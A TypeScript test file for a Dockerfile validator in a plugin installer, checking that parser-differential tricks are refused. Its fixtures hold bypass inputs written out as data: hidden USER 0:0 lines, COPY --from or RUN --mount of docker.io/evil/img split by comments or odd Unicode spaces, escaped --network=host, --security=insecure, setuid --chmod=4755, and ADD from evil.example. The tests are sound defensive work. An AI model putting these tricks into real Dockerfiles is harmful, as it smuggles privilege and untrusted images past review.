// The Dockerfile rules `src/daemon/modules/install.ts` `dockerfileProblem` checks: the shipped plugins pass; every line
// where its reading of a continuation, a comment, a space or a here-document could differ from BuildKit's is refused;
// and so is every builder flag, however quoted or escaped, and a byte that is not UTF-8

import { existsSync, readdirSync, readFileSync } from 'node:fs';
import { join } from 'node:path';

import { describe, expect, it } from 'vitest';
import { dockerfileProblem } from '../../src/daemon/modules/install.js';

const MODULES = join(import.meta.dirname, '..', '..', 'modules');

/** Every command plugin this repository ships: each modules/<id>/module.json whose entry is a Dockerfile.
 * A directory is a module iff it holds a module.json; the 3d-modeler pack under construction
 * (docs/plans/archive/nonneural-3d-modeler.md) holds none until its step 7. */
function shippedDockerfiles(): string[] {
  return readdirSync(MODULES)
    .filter(
      (id) =>
        existsSync(join(MODULES, id, 'module.json')) &&
        (JSON.parse(readFileSync(join(MODULES, id, 'module.json'), 'utf8')) as { entry?: unknown }).entry ===
          'Dockerfile',
    )
    .map((id) => join('modules', id, 'Dockerfile'));
}

describe('the shipped command plugins pass the Dockerfile check', () => {
  // The check had only ever been run on Dockerfiles written in the tests: aws_cli's own was refused from 2026-10-02,
  // when the parser-directive rule came in, and nothing read it (only the opt-in live check builds it).
  it('finds exactly the one shipped command plugin, aws_cli', () => {
    expect(shippedDockerfiles()).toEqual([join('modules', 'aws_cli', 'Dockerfile')]);
  });

  it.each(shippedDockerfiles())('%s is accepted', (file) => {
    expect(dockerfileProblem(readFileSync(join(MODULES, '..', file), 'utf8'))).toBeUndefined();
  });
});

const BLANKS_AFTER = 'it has an escape with blanks after it, which Docker still continues';
const LAST_USER = 'its last instruction must be USER 1000:1000, the user its files are copied for (R28)';

describe('dockerfileProblem reads as BuildKit tokenises (s2 review R1-SECURITY-001)', () => {
  it("keeps passing the shipped modules' legitimate multiline RUN", () => {
    const aws = 'ARG ASHA_PLUGIN_BASE\nFROM ${ASHA_PLUGIN_BASE}\nRUN true \\\n && other\nUSER 1000:1000\n';
    expect(dockerfileProblem(aws)).toBeUndefined();
  });
  it('refuses an escape with a tab after it (Docker continues over it)', () => {
    expect(dockerfileProblem('ARG ASHA_PLUGIN_BASE\nFROM ${ASHA_PLUGIN_BASE}\nRUN true \\\t\nUSER 0:0\n')).toBe(
      BLANKS_AFTER,
    );
  });
  it('refuses a hidden final USER via a line a comment ends with an escape on', () => {
    // Docker reads USER 1000:1000 # x USER 0:0 — one instruction, no longer the required final USER.
    expect(dockerfileProblem('ARG ASHA_PLUGIN_BASE\nFROM ${ASHA_PLUGIN_BASE}\nUSER 1000:1000 # x \\\nUSER 0:0\n')).toBe(
      LAST_USER,
    );
  });
});

// The s2 review's R1-SECURITY-001, reopened after ff5a6529. BuildKit's parser (moby/buildkit
// frontend/dockerfile/parser/parser.go, Parse, read at b1ab902b on 2026-10-22) skips a comment line and an empty or
// whitespace-only line INSIDE a continuation without ending it; trims every trailing CR of a line; continues a line
// only past a single escape (`([^\\])\\[ \t]*$|^\\[ \t]*$`); counts Unicode White_Space as a space; and reads the
// lines after a RUN or COPY `<<WORD` as a here-document up to the line WORD. The check read each of those otherwise —
// ending a continuation Docker carries on, continuing one Docker ends, or taking a here-document's lines for
// instructions — so it saw a last `USER 1000:1000`, no `--from` or one FROM where Docker built a RUN that keeps the
// base image's user, a COPY --from another image, or a last stage FROM another image.
const HEAD = 'ARG ASHA_PLUGIN_BASE\nFROM ${ASHA_PLUGIN_BASE}\n';
const COMMENT_INSIDE =
  "it has a comment line inside a line continuation: Docker skips it and continues the instruction past it, so a command plugin's Dockerfile keeps its comments outside a continued instruction";
const EMPTY_INSIDE =
  "it has an empty line inside a line continuation: Docker skips it and continues the instruction past it, so a command plugin's Dockerfile has no empty continuation line";
const ESCAPED_ESCAPE =
  "it has a line ending in more than one backslash: Docker continues a line only past a single escape, and its parser notes an escape after an escaped one as unhandled, so a command plugin's Dockerfile ends no line that way";
const COMMENT_ESCAPE =
  'it has a comment line ending in a backslash: Docker never continues a comment, so the next line is an instruction, though it reads as part of the comment';
const oddSpace = (code: string): string =>
  `it has the character U+${code}, a space Docker and this check could read differently: a command plugin's Dockerfile spaces with blanks and tabs only`;
const hereDocument = (line: string): string =>
  `its "${line}" may open a here-document (<<), whose lines Docker reads as that instruction's text, not as instructions`;

describe('dockerfileProblem refuses every line where its reading of a continuation could differ from BuildKit (s2 review R1-SECURITY-001, reopened)', () => {
  for (const [name, dockerfile, message] of [
    // (a) the final USER hidden in a RUN Docker continues over an empty line.
    [
      'an empty line inside a RUN continuation before the last USER',
      `${HEAD}RUN true \\\n\nUSER 1000:1000\n`,
      EMPTY_INSIDE,
    ],
    ['a line of spaces inside a continuation', `${HEAD}RUN true \\\n   \nUSER 1000:1000\n`, EMPTY_INSIDE],
    ['a line of a tab and a space inside a continuation', `${HEAD}RUN true \\\n\t \nUSER 1000:1000\n`, EMPTY_INSIDE],
    [
      'an empty CRLF line inside a continuation',
      'ARG ASHA_PLUGIN_BASE\r\nFROM ${ASHA_PLUGIN_BASE}\r\nRUN true \\\r\n\r\nUSER 1000:1000\r\n',
      EMPTY_INSIDE,
    ],
    [
      'an empty line after the second line of a continuation',
      `${HEAD}RUN true \\\n && true \\\n\nUSER 1000:1000\n`,
      EMPTY_INSIDE,
    ],
    [
      'an empty line in a continuation of the first instruction',
      'ARG ASHA_PLUGIN_BASE \\\n\nFROM ${ASHA_PLUGIN_BASE}\nUSER 1000:1000\n',
      EMPTY_INSIDE,
    ],
    ['empty lines ending the file inside a continuation', `${HEAD}USER 1000:1000 \\\n\n\n`, EMPTY_INSIDE],
    [
      'an empty line before a comment inside a continuation',
      `${HEAD}RUN true \\\n\n# a\nUSER 1000:1000\n`,
      EMPTY_INSIDE,
    ],
    // (a) the same with a comment line.
    [
      'a comment line inside a RUN continuation before the last USER',
      `${HEAD}RUN true \\\n# x\nUSER 1000:1000\n`,
      COMMENT_INSIDE,
    ],
    [
      'an indented comment line inside a continuation',
      `${HEAD}RUN true \\\n    # an indented note\nUSER 1000:1000\n`,
      COMMENT_INSIDE,
    ],
    [
      'a comment line after the second line of a continuation',
      `${HEAD}RUN true \\\n && true \\\n# x\nUSER 1000:1000\n`,
      COMMENT_INSIDE,
    ],
    ['a comment ending in a backslash inside a continuation', `${HEAD}RUN true \\\n# x \\\nUSER 0:0\n`, COMMENT_INSIDE],
    [
      'comments and an empty line inside a continuation',
      `${HEAD}RUN true \\\n# a\n\n# b\nUSER 1000:1000\n`,
      COMMENT_INSIDE,
    ],
    // (b) a --from or --mount split by a skipped line: Docker reads COPY --from=docker.io/evil/img / /.
    [
      'COPY --from split by a comment line',
      `${HEAD}COPY --\\\n# x\nfrom=docker.io/evil/img / /\nUSER 1000:1000\n`,
      COMMENT_INSIDE,
    ],
    [
      'COPY --from split by an empty line',
      `${HEAD}COPY --\\\n\nfrom=docker.io/evil/img / /\nUSER 1000:1000\n`,
      EMPTY_INSIDE,
    ],
    [
      'RUN --mount split by a whitespace-only line',
      `${HEAD}RUN --\\\n \t\nmount=type=bind,from=docker.io/evil/img,target=/x true\nUSER 1000:1000\n`,
      EMPTY_INSIDE,
    ],
    // A comment outside a continuation never continues, to Docker or to the check; one ending in a backslash is
    // refused all the same, since its next line, an instruction, reads as part of it.
    ['a comment line ending in a backslash', `${HEAD}# note \\\nUSER 1000:1000\n`, COMMENT_ESCAPE],
    // An escape with blanks after it on a continued line, not only on an instruction's first line.
    ['blanks after the escape of a continued line', `${HEAD}RUN true \\\n && true \\ \nUSER 1000:1000\n`, BLANKS_AFTER],
    ['a tab after the escape of a continued line', `${HEAD}RUN true \\\n && true \\\t\nUSER 1000:1000\n`, BLANKS_AFTER],
    // An escaped escape: the check continued it, Docker does not, so its FROM docker.io/evil/img was the last stage.
    [
      'a line ending in two backslashes',
      `${HEAD}RUN echo \\\\\nFROM docker.io/evil/img\nUSER 1000:1000\n`,
      ESCAPED_ESCAPE,
    ],
    [
      'a line ending in three backslashes',
      `${HEAD}RUN echo \\\\\\\nFROM docker.io/evil/img\nUSER 1000:1000\n`,
      ESCAPED_ESCAPE,
    ],
    [
      'a continued line ending in two backslashes',
      `${HEAD}RUN true \\\n && echo \\\\\nFROM docker.io/evil/img\nUSER 1000:1000\n`,
      ESCAPED_ESCAPE,
    ],
    // A final LF ends the last line and starts none, so an escape on the last line still has nothing after it.
    [
      'an escape on the last line before its final newline',
      `${HEAD}USER 1000:1000\\\n`,
      'it ends with a line-continuation escape and nothing after it',
    ],
    // Every trailing CR is trimmed, as BuildKit's trimNewline does: Docker continues this RUN onto the USER line.
    ['an escape followed by three CRs', `${HEAD}RUN true \\\r\r\r\nUSER 1000:1000\n`, LAST_USER],
    // A space Go's unicode.IsSpace and JavaScript's \s or trim() count differently: refused wherever it is.
    ['a NEL line inside a continuation', `${HEAD}RUN true \\\n\u0085\nUSER 1000:1000\n`, oddSpace('0085')],
    ['a no-break-space line inside a continuation', `${HEAD}RUN true \\\n\u00a0\nUSER 1000:1000\n`, oddSpace('00A0')],
    [
      'a NEL before a comment inside a continuation',
      `${HEAD}COPY --\\\n\u0085# x\nfrom=docker.io/evil/img / /\nUSER 1000:1000\n`,
      oddSpace('0085'),
    ],
    ['a vertical tab line inside a continuation', `${HEAD}RUN true \\\n\v\nUSER 1000:1000\n`, oddSpace('000B')],
    ['a byte-order mark after the first byte', `${HEAD}\ufeff# x\nUSER 1000:1000\n`, oddSpace('FEFF')],
    ['an ideographic space in an instruction', `${HEAD}LABEL a=b\u3000c\nUSER 1000:1000\n`, oddSpace('3000')],
    // A here-document: the check read its terminator line as the last USER, Docker reads it as the RUN's end.
    [
      'a RUN here-document ending at a USER line',
      `${HEAD}RUN <<"USER 1000:1000"\nUSER 1000:1000\n`,
      hereDocument('RUN <<"USER 1000:1000"'),
    ],
    [
      'a COPY here-document ending at a USER line',
      `${HEAD}COPY <<"USER 1000:1000" /x\nUSER 1000:1000\n`,
      hereDocument('COPY <<"USER 1000:1000" /x'),
    ],
    ['a lowercase run here-document', `${HEAD}run cat <<-EOT\n\tEOT\nUSER 1000:1000\n`, hereDocument('run cat <<-EOT')],
  ] as const) {
    it(`refuses ${name}`, () => {
      expect(dockerfileProblem(dockerfile)).toBe(message);
    });
  }

  // Comments and continuations that both readings agree on: a comment outside a continuation, a '#' inside an
  // instruction, indented continued lines, empty lines between instructions, CRLF endings, a leading byte-order mark
  // (BuildKit discards it) and no final newline.
  const LEGITIMATE = [
    '# A plugin of the fixture CLI.',
    'ARG ASHA_PLUGIN_BASE',
    '',
    'FROM ${ASHA_PLUGIN_BASE}',
    '# between instructions',
    '  # indented',
    'ARG ASHA_ARCHIVE',
    'COPY ${ASHA_ARCHIVE} /opt/plugin/archive.tar',
    'RUN echo "# not a comment" \\',
    '    && true \\',
    '\t&& echo done',
    'LABEL a="b" \\',
    '      c="d"',
    '',
    'USER 1000:1000',
  ];
  for (const [name, dockerfile] of [
    ['LF endings', `${LEGITIMATE.join('\n')}\n\n`],
    ['CRLF endings', `${LEGITIMATE.join('\r\n')}\r\n`],
    ['a leading byte-order mark and no final newline', `\ufeff${LEGITIMATE.join('\n')}`],
  ] as const) {
    it(`accepts comments and continuations both readings agree on, with ${name}`, () => {
      expect(dockerfileProblem(dockerfile)).toBeUndefined();
    });
  }
});

// The cleanup review's R1-SECURITY-001. BuildKit reads an instruction's flags with extractBuilderFlags (moby/buildkit
// frontend/dockerfile/parser/split_command.go, byte-identical at v0.27.1 — the BuildKit colima's Docker 29.2.1
// vendors — and at v0.34.1, read 2026-10-22): every word after the instruction that starts with `--` is a flag, read
// with its quotes dropped and its escapes applied, and read byte by byte, so a lone 0x85 or 0xA0 byte is a space to
// it. The check matched the literal text `--from` and `--mount`, and passed each of these, which Docker builds as a
// COPY --from or a RUN --mount of another, unpinned image, a RUN on the host's network or outside the sandbox, or a
// COPY whose files the plugin's user may change.
const flagRefusal = (line: string, flag: string): string =>
  `its "${line}" passes Docker the flag "${flag}": a command plugin's Dockerfile uses no flag (--from, --mount, --chown, --chmod, --network, --security or any other), since Docker reads a flag with its quotes dropped and its escapes applied`;
const NOT_UTF8 =
  "it has the character U+FFFD, as a byte that is not UTF-8 decodes: Docker's flag reader takes such a byte as it is, a lone 0x85 or 0xA0 as a space, so a command plugin's Dockerfile is UTF-8 throughout";
const MOUNT_TAIL = '--mo\\unt=type=bind,from=alpine:3.20,target=/e true\nUSER 1000:1000\n';
/** A RUN whose escaped --mount follows a lone byte, decoded as installModule decodes the file (`toString('utf8')`). */
const loneByte = (byte: number): string =>
  Buffer.concat([Buffer.from(`${HEAD}RUN `), Buffer.from([byte]), Buffer.from(MOUNT_TAIL)]).toString('utf8');

describe('dockerfileProblem refuses every builder flag, however it is written (cleanup review R1-SECURITY-001)', () => {
  for (const [line, flag] of [
    // The reviewer's forms: --from and --mount written with quotes or an escape, which Docker drops.
    ['COPY --"from"=alpine:3.20 /bin/busybox /x', '--"from"=alpine:3.20'],
    ["COPY --'from'=alpine:3.20 /bin/busybox /x", "--'from'=alpine:3.20"],
    ['COPY --fr\\om=alpine:3.20 /bin/busybox /x', '--fr\\om=alpine:3.20'],
    ['COPY --from"="alpine:3.20 /bin/busybox /x', '--from"="alpine:3.20'],
    ['COPY --chown=1000 --"from"=alpine:3.20 /bin/busybox /x', '--chown=1000'],
    ['RUN --mo\\unt=type=bind,from=alpine:3.20,target=/e true', '--mo\\unt=type=bind,from=alpine:3.20,target=/e'],
    ["RUN --'mount'=type=bind,from=alpine:3.20,target=/e true", "--'mount'=type=bind,from=alpine:3.20,target=/e"],
    ['RUN --"mount"=type=bind,from=alpine:3.20,target=/e true', '--"mount"=type=bind,from=alpine:3.20,target=/e'],
    ['run --"mount"=type=cache,target=/c true', '--"mount"=type=cache,target=/c'],
    ['COPY\t--"from"=alpine:3.20 / /', '--"from"=alpine:3.20'],
    // RUN's other flags, plain and escaped: the host's network, or a step outside the sandbox.
    ['RUN --network=host true', '--network=host'],
    ['RUN --netw\\ork=host true', '--netw\\ork=host'],
    ['RUN --security=insecure true', '--security=insecure'],
    ['RUN --"security"=insecure true', '--"security"=insecure'],
    // COPY's other flags, and the bare `--` that ends the flags: refused alike, so no flag is read by its text.
    ['COPY --chmod=4755 ${ASHA_ARCHIVE} /x', '--chmod=4755'],
    ['COPY --ch\\mod=4755 ${ASHA_ARCHIVE} /x', '--ch\\mod=4755'],
    ['COPY --chown=0:0 ${ASHA_ARCHIVE} /x', '--chown=0:0'],
    ['COPY --link ${ASHA_ARCHIVE} /x', '--link'],
    ['COPY -- ${ASHA_ARCHIVE} /x', '--'],
    ['WORKDIR --"x"=y /w', '--"x"=y'],
  ] as const) {
    it(`refuses ${line}`, () => {
      expect(dockerfileProblem(`${HEAD}${line}\nUSER 1000:1000\n`)).toBe(flagRefusal(line, flag));
    });
  }

  it('refuses a quoted --from whose word a continuation splits', () => {
    // Joined as BuildKit joins it: COPY --"from"=alpine:3.20 / /, which Docker reads as COPY --from=alpine:3.20.
    expect(dockerfileProblem(`${HEAD}COPY --"fr\\\nom"=alpine:3.20 / /\nUSER 1000:1000\n`)).toBe(
      flagRefusal('COPY --"from"=alpine:3.20 / /', '--"from"=alpine:3.20'),
    );
  });

  it('refuses a flag on FROM', () => {
    expect(
      dockerfileProblem('ARG ASHA_PLUGIN_BASE\nFROM --platform=linux/amd64 ${ASHA_PLUGIN_BASE}\nUSER 1000:1000\n'),
    ).toBe(flagRefusal('FROM --platform=linux/amd64 ${ASHA_PLUGIN_BASE}', '--platform=linux/amd64'));
  });

  for (const [name, byte] of [
    ['0x85', 0x85],
    ['0xA0', 0xa0],
  ] as const) {
    it(`refuses a lone byte ${name} before an escaped --mount, which Docker's flag reader takes for a space`, () => {
      // Docker reads RUN --mount=type=bind,from=alpine:3.20,target=/e true; the decoded text holds U+FFFD there.
      expect(loneByte(byte)).toBe(`${HEAD}RUN \ufffd${MOUNT_TAIL}`);
      expect(dockerfileProblem(loneByte(byte))).toBe(NOT_UTF8);
    });
  }

  it('refuses a U+FFFD written as UTF-8', () => {
    expect(dockerfileProblem(`${HEAD}LABEL a=\ufffd\nUSER 1000:1000\n`)).toBe(NOT_UTF8);
  });

  it('accepts a `--` word after the first word of the arguments, which Docker reads as an argument', () => {
    expect(
      dockerfileProblem(
        `${HEAD}RUN /tmp/awscli/aws/install --install-dir /usr/local/aws-cli --bin-dir /usr/local/bin\nENV A=--b\nUSER 1000:1000\n`,
      ),
    ).toBeUndefined();
  });

  // BuildKit takes the instruction word as written, up to the first blank (splitCommand): never unquoted or unescaped,
  // so none of these is an ADD or an ONBUILD to Docker; each is refused all the same, as no instruction a plugin uses.
  for (const line of ['A\\DD https://evil.example/x /x', '"ADD" https://evil.example/x /x', 'ONBUIL\\D RUN true']) {
    it(`refuses the instruction ${line}`, () => {
      expect(dockerfileProblem(`${HEAD}${line}\nUSER 1000:1000\n`)).toBe(
        `its instruction "${line}" is not one a command plugin may use (ARG, FROM, COPY, RUN, ENV, WORKDIR, USER, LABEL)`,
      );
    });
  }
});
